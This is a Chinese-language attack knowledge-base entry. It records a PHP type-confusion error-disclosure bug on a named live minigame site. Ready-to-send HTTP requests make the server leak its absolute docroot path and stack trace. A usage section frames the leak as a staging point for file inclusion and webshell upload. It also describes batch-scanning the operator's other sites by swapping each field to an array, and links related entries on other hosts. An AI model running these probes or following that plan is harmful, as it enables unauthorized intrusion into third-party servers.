## 结论

`/football/api/football.php` 接收 JSON body，对 `userId` 无类型校验直接送进 `trim()`。
把 `userId` 从字符串 `"1"` 改成数组 `["1"]`，PHP 抛未捕获 `TypeError`；因 `display_errors` 开启，
错误以 HTML 形式随 **HTTP 200** 直接回显，泄露：

- 站点物理绝对路径：`/home/ali10admin/web/minigame.minigame10.work/public_html/football/api/football.php`
- 行号：`:28`
- 完整调用栈（`#0 .../football/api/football.php(28): trim()`）
- 由此可推断 PHP 版本分支（PHP 8.x 语义，trim 参数类型报错为 TypeError）

## 复现

基线（对照组，正常业务分支）：

```
POST /football/api/football.php HTTP/2
Host: bb88hka.minigame10.work
Content-Type: application/json

{"userId":"1","currentRound":1,"totalRounds":10}
```

响应：

```
HTTP 200
{"status":"error","status_code":500,"message":"User not found","data":null}
```

触发（唯一差异：userId 变数组）：

```
POST /football/api/football.php HTTP/2
Host: bb88hka.minigame10.work
Content-Type: application/json

{"userId":["1"],"currentRound":1,"totalRounds":10}
```

响应（HTTP 仍 200）：

```
<br />
<b>Fatal error</b>: Uncaught TypeError: trim(): Argument #1 ($string) must be of type string,
array given in /home/ali10admin/web/minigame.minigame10.work/public_html/football/api/football.php:28
Stack trace:
#0 /home/ali10admin/web/minigame.minigame10.work/public_html/football/api/football.php(28): trim()
#1 {main}
  thrown in /home/ali10admin/web/minigame.minigame10.work/public_html/football/api/football.php on line 28
```

## 判据

三条同时满足才算成立：

1. HTTP 状态码 **200**（不是 500——500 通常意味着错误被捕获或由 PHP-FPM 返回默认页，不含路径）；
2. 响应体含 `Fatal error` / `Uncaught TypeError`；
3. 响应体含 docroot 绝对路径 + `on line <N>` + `Stack trace:`。

## 用法价值

- 拿到 docroot 后可精确定位同站群其它目录（如 `/shared_files/handlers/`、`/football/api/`），
  为 LFI / 写马 / 目录越权判定提供落点。
- 同型类型混淆在站群 `login_handler.php` 的 `userId` 上历史出现过：**同一套代码风格可批量扫**，
  把 `userId, userName, token, roundId, gameType, orderId` 等字段逐个换数组即可，每个命中单独记行号。
- 只泄露路径与行号，无数据外泄，属 low；单独成 chain 时的作用是打点而非入口。

## 相邻条目

`kb id=486`（w.xiaoyi.l2.ink `/api/sign/check` 数组参数致 Fatal Error）是同一类技巧的另一个实现在不同产品上；
`kb id=806`（同任务 AICHAT）含 `login_handler.php` 的 userId 类型混淆，可一并参考。